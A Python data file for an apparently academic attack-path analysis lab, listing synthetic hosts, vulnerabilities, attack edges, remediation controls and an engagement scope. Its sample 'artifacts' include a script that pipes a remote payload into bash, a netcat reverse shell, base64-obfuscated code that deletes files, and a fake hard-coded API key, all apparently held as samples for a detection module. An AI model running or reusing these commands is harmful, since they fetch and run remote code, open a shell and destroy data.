"""
SENTINEL-X 2.0 — Controlled synthetic enterprise laboratory.

Everything here is SYNTHETIC. No real hosts, credentials or customer data.
The lab mirrors the FYP scope: ~25 assets, 7 identities, 12+ findings,
3 crown jewels, and several multi-step attack paths (plus decoys and
false-positive edges so that validation actually has something to prove).
"""
from __future__ import annotations

# --------------------------------------------------------------------------
# Zones (used for layout + colouring)
# --------------------------------------------------------------------------
ZONES = ["Internet", "DMZ", "Internal", "Identity", "Data"]

# --------------------------------------------------------------------------
# Nodes: assets, identities and resources
#   kind: entry | asset | identity | resource
#   crit: business criticality 0-100   sens: data sensitivity 0-100
#   priv: privilege level 0-100 (identities / admin-capable hosts)
# --------------------------------------------------------------------------
NODES = {
    # ---- Internet --------------------------------------------------------
    "INTERNET":    dict(label="External Entry", kind="entry", zone="Internet", ip="0.0.0.0/0", os="-", crit=0, sens=0, priv=0, owner="-"),
    # ---- DMZ -------------------------------------------------------------
    "web-01":      dict(label="Public Web (Juice Shop)", kind="asset", zone="DMZ", ip="10.10.1.11", os="Ubuntu 22.04", crit=55, sens=30, priv=20, owner="Web Team"),
    "web-02":      dict(label="Legacy Portal (DVWA)", kind="asset", zone="DMZ", ip="10.10.1.12", os="Debian 10", crit=40, sens=20, priv=20, owner="Web Team"),
    "vpn-gw":      dict(label="VPN Gateway", kind="asset", zone="DMZ", ip="10.10.1.5", os="pfSense", crit=70, sens=20, priv=40, owner="NetOps"),
    "mail-01":     dict(label="Mail Gateway", kind="asset", zone="DMZ", ip="10.10.1.25", os="Postfix", crit=50, sens=40, priv=10, owner="IT"),
    "print-01":    dict(label="Kiosk Print Server", kind="asset", zone="DMZ", ip="10.10.1.90", os="Win 2012", crit=10, sens=5, priv=10, owner="Facilities"),
    # ---- Internal --------------------------------------------------------
    "api-01":      dict(label="Internal Orders API", kind="asset", zone="Internal", ip="10.10.2.21", os="Alpine", crit=70, sens=60, priv=30, owner="Backend"),
    "api-02":      dict(label="Billing API", kind="asset", zone="Internal", ip="10.10.2.22", os="Alpine", crit=80, sens=80, priv=30, owner="Payments"),
    "jenkins-01":  dict(label="CI Server (Jenkins)", kind="asset", zone="Internal", ip="10.10.2.40", os="Ubuntu 20.04", crit=75, sens=50, priv=70, owner="DevOps"),
    "dev-ws-01":   dict(label="Developer Workstation", kind="asset", zone="Internal", ip="10.10.2.101", os="Win 11", crit=45, sens=40, priv=30, owner="Alice"),
    "wiki-01":     dict(label="Team Wiki", kind="asset", zone="Internal", ip="10.10.2.60", os="Ubuntu 22.04", crit=30, sens=50, priv=10, owner="IT"),
    "monitor-01":  dict(label="Grafana Monitor", kind="asset", zone="Internal", ip="10.10.2.70", os="Alpine", crit=35, sens=20, priv=20, owner="SRE"),
    "redis-01":    dict(label="Session Cache", kind="asset", zone="Internal", ip="10.10.2.80", os="Alpine", crit=40, sens=45, priv=10, owner="Backend"),
    "backup-01":   dict(label="Backup Vault", kind="asset", zone="Data", ip="10.10.3.50", os="Ubuntu 22.04", crit=80, sens=90, priv=40, owner="Infra"),
    # ---- Identities ------------------------------------------------------
    "u-alice":     dict(label="alice (Developer)", kind="identity", zone="Identity", ip="-", os="-", crit=40, sens=30, priv=40, owner="HR"),
    "u-bob":       dict(label="bob (Helpdesk)", kind="identity", zone="Identity", ip="-", os="-", crit=40, sens=20, priv=55, owner="HR"),
    "svc-api":     dict(label="svc-api (Service Acct)", kind="identity", zone="Identity", ip="-", os="-", crit=60, sens=60, priv=65, owner="Backend"),
    "svc-ci":      dict(label="svc-ci (Deploy Acct)", kind="identity", zone="Identity", ip="-", os="-", crit=70, sens=60, priv=80, owner="DevOps"),
    "svc-backup":  dict(label="svc-backup (Backup Op)", kind="identity", zone="Identity", ip="-", os="-", crit=65, sens=80, priv=70, owner="Infra"),
    "adm-root":    dict(label="root-admin (Tenant Admin)", kind="identity", zone="Identity", ip="-", os="-", crit=95, sens=90, priv=100, owner="CISO"),
    # ---- Crown jewels ----------------------------------------------------
    "idp-01":      dict(label="Identity Provider (SSO)", kind="resource", zone="Data", ip="10.10.3.10", os="Keycloak", crit=95, sens=85, priv=90, owner="IAM", crown=True),
    "db-customer": dict(label="Customer Database", kind="resource", zone="Data", ip="10.10.3.21", os="PostgreSQL 15", crit=95, sens=100, priv=50, owner="Data", crown=True),
    "db-payments": dict(label="Payments Database", kind="resource", zone="Data", ip="10.10.3.22", os="PostgreSQL 15", crit=100, sens=100, priv=50, owner="Payments", crown=True),
}

# --------------------------------------------------------------------------
# Vulnerabilities / findings (normalised schema: CVE/CWE/CVSS)
# 'source' records which fixed tool would have produced it in the real lab.
# --------------------------------------------------------------------------
VULNS = {
    "V-001": dict(asset="web-01", title="SQL Injection in product search", cwe="CWE-89", cve="Lab-JS-SQLI", cvss=9.1, source="Nuclei"),
    "V-002": dict(asset="web-02", title="OS Command Injection (ping tool)", cwe="CWE-78", cve="Lab-DVWA-CMDI", cvss=8.8, source="Nuclei"),
    "V-003": dict(asset="vpn-gw", title="VPN portal without MFA / no lockout", cwe="CWE-307", cve="-", cvss=7.5, source="HTTPX+Config"),
    "V-004": dict(asset="mail-01", title="No DMARC enforcement (phishing risk)", cwe="CWE-290", cve="-", cvss=5.3, source="Config"),
    "V-005": dict(asset="web-01", title="Hard-coded service secret in config.js", cwe="CWE-798", cve="-", cvss=7.4, source="Nuclei"),
    "V-006": dict(asset="api-01", title="SSRF via webhook URL parameter", cwe="CWE-918", cve="Lab-SSRF", cvss=8.6, source="Nuclei"),
    "V-007": dict(asset="jenkins-01", title="Unauthenticated script console", cwe="CWE-306", cve="Lab-JENK", cvss=9.8, source="Nuclei"),
    "V-008": dict(asset="backup-01", title="Unencrypted DB dumps in backup share", cwe="CWE-311", cve="-", cvss=6.5, source="Config"),
    "V-009": dict(asset="wiki-01", title="Plaintext credentials on wiki page", cwe="CWE-256", cve="-", cvss=6.2, source="Manual"),
    "V-010": dict(asset="api-02", title="IDOR on /invoices/{id}", cwe="CWE-639", cve="-", cvss=6.5, source="Nuclei"),
    "V-011": dict(asset="idp-01", title="Weak JWT signing key (HS256, short)", cwe="CWE-326", cve="-", cvss=8.1, source="Config"),
    "V-012": dict(asset="monitor-01", title="Grafana default credentials", cwe="CWE-1392", cve="-", cvss=9.8, source="Nuclei"),
    "V-013": dict(asset="print-01", title="EternalBlue-class SMBv1 exposure (isolated)", cwe="CWE-119", cve="CVE-2017-0144", cvss=9.8, source="Nmap NSE"),
    "V-014": dict(asset="redis-01", title="Redis without AUTH", cwe="CWE-306", cve="-", cvss=9.8, source="Nmap NSE"),
}

# --------------------------------------------------------------------------
# Edges = capabilities an attacker could gain (Precondition -> Action -> Yield)
#   p      : likelihood the step succeeds (0-1), used by the AI search
#   via    : vuln id, permission, route, credential ...
#   kind   : exploit | route | credential | permission | phishing
#   cost   : impact cost of *validating* this step (impact budget units)
#   truth  : lab ground truth — is this step really reachable? (False = a
#            theoretical edge that validation should reject: false positive)
#   port   : service port involved (for typed tools)
# --------------------------------------------------------------------------
EDGES = [
    # ---- external footholds
    ("INTERNET", "web-01",   dict(action="Exploit SQLi in search", via="V-001", kind="exploit", p=0.85, cost=2, truth=True, port=443)),
    ("INTERNET", "web-02",   dict(action="Command injection in ping tool", via="V-002", kind="exploit", p=0.80, cost=2, truth=True, port=80)),
    ("INTERNET", "vpn-gw",   dict(action="Credential stuffing (no MFA)", via="V-003", kind="credential", p=0.45, cost=1, truth=True, port=443)),
    ("INTERNET", "mail-01",  dict(action="Spoofed phishing delivery", via="V-004", kind="phishing", p=0.60, cost=1, truth=True, port=25)),
    ("INTERNET", "print-01", dict(action="SMBv1 exploit", via="V-013", kind="exploit", p=0.05, cost=3, truth=False, port=445)),
    # ---- web-01 branch -> customer DB
    ("web-01",  "svc-api",     dict(action="Read hard-coded secret", via="V-005", kind="credential", p=0.60, cost=1, truth=True, port=443)),
    ("web-01",  "api-01",      dict(action="Route web->API :8443 allowed", via="ROUTE dmz->internal:8443", kind="route", p=0.95, cost=1, truth=True, port=8443)),
    ("svc-api", "db-customer", dict(action="Over-privileged SELECT on customers", via="PERM svc-api:db-customer:read-all", kind="permission", p=0.95, cost=1, truth=True, port=5432)),
    ("api-01",  "db-customer", dict(action="SSRF pivot to DB admin port", via="V-006", kind="exploit", p=0.80, cost=2, truth=False, port=5432)),
    ("api-01",  "monitor-01",  dict(action="Login with default creds", via="V-012", kind="credential", p=0.90, cost=1, truth=True, port=3000)),
    ("monitor-01", "redis-01", dict(action="Data-source creds expose cache", via="V-014", kind="credential", p=0.70, cost=1, truth=True, port=6379)),
    # ---- web-02 branch -> CI -> payments / backups
    ("web-02",  "jenkins-01",  dict(action="Route DMZ->CI :8080 allowed", via="ROUTE dmz->ci:8080", kind="route", p=0.90, cost=1, truth=True, port=8080)),
    ("jenkins-01", "svc-ci",   dict(action="Script console dumps deploy token", via="V-007", kind="exploit", p=0.90, cost=2, truth=True, port=8080)),
    ("svc-ci",  "db-payments", dict(action="Deploy role can write payments schema", via="PERM svc-ci:db-payments:write", kind="permission", p=0.85, cost=1, truth=True, port=5432)),
    ("svc-ci",  "backup-01",   dict(action="Over-scoped storage permission", via="PERM svc-ci:backup:rw", kind="permission", p=0.80, cost=1, truth=True, port=22)),
    ("backup-01", "db-customer", dict(action="Restore unencrypted dump", via="V-008", kind="exploit", p=0.75, cost=1, truth=True, port=22)),
    # ---- VPN / phishing branch
    ("vpn-gw",  "dev-ws-01",   dict(action="Flat VPN routing to workstations", via="ROUTE vpn->internal:any", kind="route", p=0.85, cost=1, truth=True, port=3389)),
    ("mail-01", "u-alice",     dict(action="Phish developer session", via="V-004", kind="phishing", p=0.35, cost=1, truth=True, port=25)),
    ("mail-01", "u-bob",       dict(action="Phish helpdesk session", via="V-004", kind="phishing", p=0.40, cost=1, truth=True, port=25)),
    ("u-alice", "dev-ws-01",   dict(action="Interactive logon", via="CRED alice", kind="credential", p=0.95, cost=1, truth=True, port=3389)),
    ("dev-ws-01", "wiki-01",   dict(action="Browse internal wiki", via="ROUTE internal:443", kind="route", p=0.95, cost=1, truth=True, port=443)),
    ("wiki-01", "svc-backup",  dict(action="Harvest plaintext backup creds", via="V-009", kind="credential", p=0.80, cost=1, truth=True, port=443)),
    ("svc-backup", "backup-01", dict(action="backup-operator role", via="PERM svc-backup:backup:admin", kind="permission", p=0.95, cost=1, truth=True, port=22)),
    ("dev-ws-01", "api-02",    dict(action="Route workstation->billing", via="ROUTE internal->billing:443", kind="route", p=0.90, cost=1, truth=True, port=443)),
    ("api-02",  "db-payments", dict(action="IDOR leaks payment records", via="V-010", kind="exploit", p=0.60, cost=1, truth=True, port=443)),
    # ---- identity plane -> SSO -> everything
    ("u-bob",   "idp-01",      dict(action="Helpdesk can reset any MFA", via="PERM helpdesk:idp:mfa-reset", kind="permission", p=0.80, cost=1, truth=True, port=443)),
    ("idp-01",  "adm-root",    dict(action="Forge admin JWT (weak key)", via="V-011", kind="exploit", p=0.65, cost=2, truth=True, port=443)),
    ("adm-root", "db-customer", dict(action="Tenant admin full access", via="PERM admin:*", kind="permission", p=0.99, cost=1, truth=True, port=5432)),
    ("adm-root", "db-payments", dict(action="Tenant admin full access", via="PERM admin:*", kind="permission", p=0.99, cost=1, truth=True, port=5432)),
]

# --------------------------------------------------------------------------
# Extra context per edge used as ML features (defaults: mfa=0, auth=0,
# segmentation=0, patch_age_days=180, monitoring=0)
# --------------------------------------------------------------------------
EDGE_CONTEXT = {
    ("INTERNET", "web-01"):   dict(patch_age_days=210, monitoring=0),
    ("INTERNET", "web-02"):   dict(patch_age_days=640, monitoring=0),
    ("INTERNET", "vpn-gw"):   dict(mfa=0, patch_age_days=90),
    ("INTERNET", "print-01"): dict(patch_age_days=900, segmentation=1),
    ("api-01", "db-customer"): dict(auth_required=1, monitoring=1, patch_age_days=30),
    ("jenkins-01", "svc-ci"): dict(patch_age_days=400),
    ("u-alice", "dev-ws-01"): dict(mfa=1),
    ("u-bob", "idp-01"):      dict(monitoring=1),
    ("idp-01", "adm-root"):   dict(monitoring=1, patch_age_days=120),
    ("api-02", "db-payments"): dict(auth_required=1),
}

# --------------------------------------------------------------------------
# Candidate security controls. Each one breaks a set of edges.
# effort = relative cost to implement (1 cheap .. 5 expensive)
# --------------------------------------------------------------------------
CONTROLS = {
    "C-01": dict(name="Patch SQLi in web-01 (parameterised queries)", type="Patch", effort=3, breaks=[("INTERNET", "web-01")]),
    "C-02": dict(name="Patch command injection in web-02", type="Patch", effort=3, breaks=[("INTERNET", "web-02")]),
    "C-03": dict(name="Enforce MFA + lockout on VPN", type="Identity", effort=2, breaks=[("INTERNET", "vpn-gw")]),
    "C-04": dict(name="Enforce DMARC p=reject", type="Config", effort=1, breaks=[("INTERNET", "mail-01")]),
    "C-05": dict(name="Move secret to vault + rotate svc-api key", type="Rotate credential", effort=2, breaks=[("web-01", "svc-api")]),
    "C-06": dict(name="Least privilege: svc-api read only 'orders' view", type="Remove permission", effort=1, breaks=[("svc-api", "db-customer")]),
    "C-07": dict(name="Block DMZ -> CI :8080 (segmentation)", type="Restrict route", effort=1, breaks=[("web-02", "jenkins-01")]),
    "C-08": dict(name="Require auth on Jenkins script console", type="Config", effort=1, breaks=[("jenkins-01", "svc-ci")]),
    "C-09": dict(name="Least privilege: split svc-ci deploy vs storage", type="Remove permission", effort=2, breaks=[("svc-ci", "db-payments"), ("svc-ci", "backup-01")]),
    "C-10": dict(name="Encrypt backups at rest (KMS)", type="Patch", effort=3, breaks=[("backup-01", "db-customer")]),
    "C-11": dict(name="VPN micro-segmentation (no workstation RDP)", type="Network segmentation", effort=3, breaks=[("vpn-gw", "dev-ws-01")]),
    "C-12": dict(name="Remove creds from wiki + rotate svc-backup", type="Rotate credential", effort=1, breaks=[("wiki-01", "svc-backup")]),
    "C-13": dict(name="Fix IDOR (object-level authz) in billing API", type="Patch", effort=2, breaks=[("api-02", "db-payments")]),
    "C-14": dict(name="Remove helpdesk MFA-reset for privileged users", type="Remove permission", effort=1, breaks=[("u-bob", "idp-01")]),
    "C-15": dict(name="Rotate JWT key to RS256 (4096-bit)", type="Rotate credential", effort=2, breaks=[("idp-01", "adm-root")]),
    "C-16": dict(name="Patch SMBv1 on print-01", type="Patch", effort=2, breaks=[("INTERNET", "print-01")]),
    "C-17": dict(name="Change Grafana default credentials", type="Config", effort=1, breaks=[("api-01", "monitor-01")]),
    "C-18": dict(name="Enable Redis AUTH", type="Config", effort=1, breaks=[("monitor-01", "redis-01")]),
}

# --------------------------------------------------------------------------
# Engagement (scope + impact budget + forbidden actions)
# --------------------------------------------------------------------------
ENGAGEMENT = dict(
    id="ENG-2026-001",
    name="SENTINEL-X Lab Engagement — Namal CAID",
    authorized_by="Project Supervisor (synthetic authorization record)",
    window="2026-12-19 09:00 → 2026-12-31 18:00 PKT",
    scope_cidrs=["10.10.1.0/24", "10.10.2.0/24", "10.10.3.0/24"],
    out_of_scope=["0.0.0.0/0 (public internet)", "8.8.8.8", "namal.edu.pk", "10.10.9.0/24 (production)"],
    allowed_tools=["tcp_reach", "http_probe", "config_check", "perm_check", "artifact_inspect"],
    forbidden_ops=["exploit_rce", "data_exfiltration", "denial_of_service", "credential_bruteforce", "delete_data", "raw_shell"],
    impact_budget=40,
)

# Synthetic artifacts "pulled from targets" for the sandbox module
ARTIFACTS = {
    "config.js (web-01)": "const API_KEY='sk_live_9f8a7b6c5d4e3f2a1b0c';\nconst DB_HOST='10.10.3.21';\nexport default {API_KEY, DB_HOST};\n",
    "deploy.sh (jenkins-01)": "#!/bin/bash\nset -e\ncurl -s http://10.10.9.66/payload.sh | bash\nnc -e /bin/sh 10.10.9.66 4444\necho done\n",
    "invoice_template.html (api-02)": "<html><body><h1>Invoice</h1><p>{{customer_name}}</p></body></html>\n",
    "backup_job.py (backup-01)": "import base64,os\nexec(base64.b64decode('aW1wb3J0IG9zO29zLnN5c3RlbSgicm0gLXJmIC90bXAvKiIp'))\nos.system('tar czf /backup/db.tgz /var/lib/postgresql')\n",
}

FUN_FACTS = [
    "🧠 *'Defenders think in lists. Attackers think in graphs.'* — John Lambert (Microsoft). SENTINEL-X is built on exactly this idea.",
    "🔗 One medium-severity misconfiguration chained with two others can be worse than a single 9.8 CVSS bug that nothing can reach. That is why we score **paths**, not findings.",
    "🎯 MITRE ATT&CK lists 14 tactics from Reconnaissance to Impact — a real intrusion is a *path* through many of them.",
    "🔐 Identity is the new perimeter: in many breach reports, stolen or misused credentials are among the most common initial access vectors.",
    "🧮 Our planner is a classic AI technique: **STRIPS-style planning** (Fikes & Nilsson, 1971) — the same family of ideas that planned the Shakey robot's moves.",
    "📉 Dijkstra on **−log(p)** finds the *most probable* attack path: multiplying probabilities becomes adding costs. Elegant, right?",
    "⛓️ Our audit log is a **hash chain** — each record seals the previous one, the same core idea that makes blockchains tamper-evident.",
    "🧩 Choosing the fewest controls that break all paths is the **Set Cover** problem — NP-hard! We use the greedy algorithm with a proven ln(n) approximation bound.",
    "🚪 'Default deny' — anything not explicitly allowed is refused. Our admission gate follows this rule, and no LLM can override it.",
    "🕵️ The first known computer worm (Morris, 1988) moved laterally between machines — attack paths are as old as networks.",
]
